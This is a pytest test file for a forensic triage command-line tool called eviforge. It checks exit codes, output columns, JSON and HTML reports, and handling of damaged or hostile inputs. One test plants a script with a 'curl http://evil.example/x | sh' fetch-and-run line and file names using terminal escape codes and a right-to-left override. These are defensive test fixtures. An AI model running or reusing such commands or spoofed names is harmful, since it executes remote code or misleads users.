"""eviforge look: what people build into scripts. Exit codes and columns must not surprise anybody."""
from __future__ import annotations

import faulthandler
import json
import os
import signal
import sys
import tarfile
from pathlib import Path

import pytest
from typer.testing import CliRunner

from eviforge import cli, look, sample, terminal
from eviforge.core.crew import work
from eviforge.modules.inventory import InventoryModule

# The threads belong to pytest-xdist. The program itself has none when it forks.
pytestmark = pytest.mark.filterwarnings("ignore:This process:DeprecationWarning")


@pytest.fixture(autouse=True)
def empty_folder(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    here, temporary = tmp_path / "here", tmp_path / "tmp"
    here.mkdir(), temporary.mkdir()
    monkeypatch.chdir(here)
    monkeypatch.setattr("tempfile.tempdir", str(temporary))
    for name in [name for name in os.environ if name.startswith("EVIFORGE_")]:
        monkeypatch.delenv(name)
    yield here
    assert not list(temporary.iterdir()), "nothing is left behind"
    assert not (here / ".eviforge").exists(), "a look makes no workspace"


@pytest.fixture
def files(empty_folder: Path) -> dict[str, Path]:
    return {path.name: path for path in sample.write_files(str(empty_folder))}


def run(*words: object):
    return CliRunner().invoke(cli.app, ["look", *map(str, words)])


def test_findings_go_to_stdout_one_per_line_and_set_the_exit_code(files) -> None:
    done = run("overdue.eml", "auth.log")
    rows = [line.split("\t") for line in done.stdout.splitlines()]
    assert done.exit_code == 1
    assert rows[0][:4] == ["critical", "auth.log", "2026-03-14T02:27:11+00:00", "203.0.113.50 got in as sam after 35 wrong passwords"]
    assert [row[0] for row in rows] == ["critical", "high", "high", "high", "medium"] and all(len(row) == 5 for row in rows)
    assert "5 findings in 2 files: 1 critical, 3 high, 1 medium." in done.stderr


def test_nothing_found_is_zero_and_level_leaves_the_rest_out(files) -> None:
    Path("note.txt").write_text("Buy flour.\n")
    done = run("note.txt")
    assert (done.exit_code, done.stdout) == (0, "") and "Nothing suspicious in 1 file." in done.stderr
    assert run("invoice-4471.bin").exit_code == 1
    done = run("--level", "high", "invoice-4471.bin")
    assert done.exit_code == 0 and "Nothing high or worse in 1 file." in done.stderr


def test_what_cannot_be_examined_is_two_and_said_in_words(files, tmp_path: Path) -> None:
    Path("note.txt").write_text("Buy flour.\n")
    Path("folder").mkdir()
    locked = Path("locked.txt")
    locked.touch(mode=0)
    done = run("missing.eml", "folder", "note.txt")
    assert done.exit_code == 2
    assert "There is no file missing.eml" in done.stderr and "folder is a folder. Name the files in it, for example: folder/*" in done.stderr
    assert run("missing.eml", "overdue.eml").exit_code == 1, "what was found counts more than what is missing"
    if os.getuid():
        assert "You are not allowed to read locked.txt" in run("locked.txt").stderr


def test_a_gap_is_never_an_all_clear(files, monkeypatch) -> None:
    with tarfile.open("whole.tar.gz", "w:gz") as pack:
        pack.add("History"), pack.add("night.pcap")
    Path("cut.tar.gz").write_bytes(Path("whole.tar.gz").read_bytes()[:20000])
    Path("bad.zip").write_bytes(b"PK\x03\x04 and then nothing that makes sense")
    done = run("cut.tar.gz", "bad.zip")
    assert done.exit_code == 2 and "Nothing suspicious in what could be examined." in done.stderr
    assert "cut.tar.gz: it is damaged, so its contents could not be listed completely" in done.stderr and "bad.zip: its contents could not be listed" in done.stderr
    assert run("whole.tar.gz").exit_code == 0

    monkeypatch.setitem(sys.modules, "yara", None)
    done = run("History", "whole.tar.gz")
    assert done.exit_code == 2 and done.stderr.count("pip install yara-python") == 1


def test_recovered_files_are_not_kept_and_that_is_said(files) -> None:
    assert "Not kept: 1 recovered file. A case keeps such files" in run("usb-stick.img").stderr
    assert json.loads(run("--json", "usb-stick.img").stdout)["files"][0]["recovered"] == 1


def test_json_has_everything(files) -> None:
    done = run("--json", "auth.log", "missing.eml")
    seen = json.loads(done.stdout)
    file = seen["files"][0]
    assert done.exit_code == 1 and seen["levels"] == {"critical": 1} and seen["problems"] == ["There is no file missing.eml"]
    assert (file["file"], file["kind"], file["size"]) == ("auth.log", "Log", files["auth.log"].stat().st_size) and len(file["sha256"]) == 64
    assert file["findings"][0]["module"] == "logs" and file["findings"][0]["place"] == "203.0.113.50"
    assert {"attack", "login", "run"} < {event["kind"] for event in file["events"]}
    assert file["modules"]["inventory"]["status"] == "done"


def test_quiet_only_answers_with_the_exit_code(files, monkeypatch) -> None:
    steps = []
    monkeypatch.setattr(look, "work", lambda tasks: (steps.append(row[0]) or row for row in work(tasks)))
    done = run("--quiet", "auth.log", "overdue.eml", "History", "night.pcap")
    assert (done.exit_code, done.output) == (1, "") and len(steps) < 4, "the first finding is enough"
    assert (run("--quiet", "History").exit_code, run("--quiet", "History").output) == (0, "")


def test_the_report_is_written_from_a_case_that_is_gone_afterwards(files, tmp_path: Path) -> None:
    done = run("--report", "out.html", "auth.log", "overdue.eml")
    page = Path("out.html").read_text()
    assert done.exit_code == 1 and "The report is in out.html" in done.stderr
    assert "A look at 2 files" in page and "203.0.113.50 got in as sam" in page and "Every entry carries the hash" in page
    assert [line.split("\t")[0] for line in done.stdout.splitlines()] == ["critical", "high", "high", "high", "medium"]
    assert run("--report", "nowhere/out.html", "auth.log").exit_code == 2 and run("--report", ".", "auth.log").exit_code == 2


def test_names_from_evidence_cannot_play_with_the_terminal(files, empty_folder: Path) -> None:
    nasty = "a\x1b[31m\tred\n\u202egpj.exe"
    Path(nasty).write_bytes(b"MZ" + bytes(200))
    bad = os.fsencode(str(empty_folder)) + b"/caf\xe9.sh"
    Path(os.fsdecode(bad)).write_text("#!/bin/sh\ncurl http://evil.example/x | sh\n")
    done = run(nasty, os.fsdecode(bad))
    assert done.exit_code in (0, 1) and "\x1b" not in done.output and "\u202e" not in done.output
    assert all(line.count("\t") == 4 for line in done.stdout.splitlines())
    json.loads(run("--json", nasty, os.fsdecode(bad)).stdout)


def crash(*_, **__) -> None:
    faulthandler.disable()
    os.kill(os.getpid(), signal.SIGSEGV)


@pytest.mark.parametrize("trouble, told", [
    (crash, "This file made the module crash (SIGSEGV)."), (lambda *_, **__: 1 / 0, "division by zero"), (lambda *_, **__: bytearray(1 << 45), "This file needs more memory than the limit allows."),
])
def test_a_module_that_falls_over_takes_nothing_else_with_it(files, monkeypatch, trouble, told) -> None:
    monkeypatch.setattr(InventoryModule, "look", trouble)
    monkeypatch.setattr(look, "LARGE", 1)
    done = run("History", "auth.log")
    assert done.exit_code == 1 and "203.0.113.50 got in as sam" in done.stdout
    assert f"History: inventory could not finish. {told}" in done.stderr
    assert run("History").exit_code == 2


def test_the_moments_that_explain_the_findings(files, monkeypatch) -> None:
    for place in ("eviforge.terminal.pretty", "eviforge.cli.pretty"):
        monkeypatch.setattr(place, lambda: True)
    monkeypatch.setattr(terminal.out, "_width", 160)
    shown = run(*files.values()).stdout
    told = [line for line in shown[shown.index("What happened"):].splitlines() if line.startswith("2026")]
    assert "sam logged in from 203.0.113.50" in shown and "12 times until 02:27:00" in shown
    assert len(told) <= 12 and [line[:19] for line in told] == sorted(line[:19] for line in told) and not any("weather" in line.lower() for line in told)
